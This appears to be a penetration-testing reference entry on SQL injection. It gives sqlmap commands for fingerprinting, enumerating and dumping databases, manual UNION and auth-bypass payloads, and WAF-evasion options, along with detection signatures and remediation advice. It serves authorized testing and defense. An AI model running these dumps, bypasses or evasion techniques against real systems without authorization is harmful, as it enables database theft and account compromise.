---
id: WEB-SQLI
title: "SQL Injection"
category: web-application
attack: ["T1190"]
platforms: ["web", "linux", "windows"]
tags: ["sqli", "sqlmap", "database", "injection"]
tools: ["sqlmap", "ghauri", "burpsuite"]
risk: medium
---
# SQL Injection

> **ATT&CK:** T1190 · **Category:** Web Application (VAPT) · **Platforms:** web, linux, windows · **OPSEC risk:** medium

## Overview

SQL injection occurs when user-controlled input is concatenated into a SQL query, letting an attacker alter query logic to read, modify, or exfiltrate database contents and sometimes execute OS commands. On engagements it is a top finding against legacy apps, search/filter parameters, and login forms. Exploitation ranges from authentication bypass and UNION-based data extraction to fully blind boolean/time-based inference.

## Commands

```bash
# Detect injection and fingerprint the DBMS/version non-interactively.
sqlmap -u "https://<TARGET>/item.php?id=1" --batch --banner
# Enumerate available databases once a vector is confirmed.
sqlmap -u "https://<TARGET>/item.php?id=1" --dbs --batch
# Dump a table from a saved Burp request (handles POST/headers/cookies).
sqlmap -r <REQUEST_FILE>.txt --batch --dump -D <DB> -T <TABLE>
# Test POST body with maximum payload breadth for stubborn parameters.
sqlmap -u "https://<TARGET>/login" --data="user=a&pass=b" --level=5 --risk=3 --batch
# Manual UNION probe; adjust NULL count to the column number, place @@version in a reflected column.
' UNION SELECT NULL,@@version,NULL-- -
# Classic boolean auth-bypass payload for a login username field.
' OR '1'='1'-- -
# Lower-signature run: rotate User-Agent, throttle requests, and obfuscate payloads to evade basic WAF rules.
sqlmap -u "https://<TARGET>/item.php?id=1" --batch --random-agent --delay 1 --tamper=space2comment
```

## Detection & OPSEC

Automated tools like sqlmap are loud - web/WAF logs show thousands of requests with encoded quotes, UNION/SLEEP keywords, and (by default) a 'sqlmap' User-Agent. WAFs (ModSecurity CRS, cloud WAFs) fire on signatures such as ' OR 1=1, UNION SELECT, and sleep()/benchmark(). Time-based blind injection produces characteristic uniform response delays visible in access logs and APM latency metrics. DB audit logs (e.g. MySQL general_log, SQL Server audit, PostgreSQL log_statement) capture malformed/anomalous queries. Reduce noise with --random-agent, --delay/--safe-url, --tamper scripts, and by narrowing to a single confirmed parameter rather than crawling.

## Remediation

Use parameterized queries / prepared statements or a vetted ORM for every database access - never string-concatenate input. Apply least-privilege DB accounts (no FILE/xp_cmdshell, read-only where possible, no DBA). Add input validation/allowlisting for structural elements (column/table names, ORDER BY) that cannot be parameterized. Disable verbose SQL error messages to users. Deploy a WAF in blocking mode as defense-in-depth and alert on UNION/SLEEP/benchmark patterns. Enable DB query logging and monitor for anomalous query shapes and bulk data reads.

## References

- https://owasp.org/www-community/attacks/SQL_Injection
- https://portswigger.net/web-security/sql-injection
- https://github.com/sqlmapproject/sqlmap/wiki/Usage

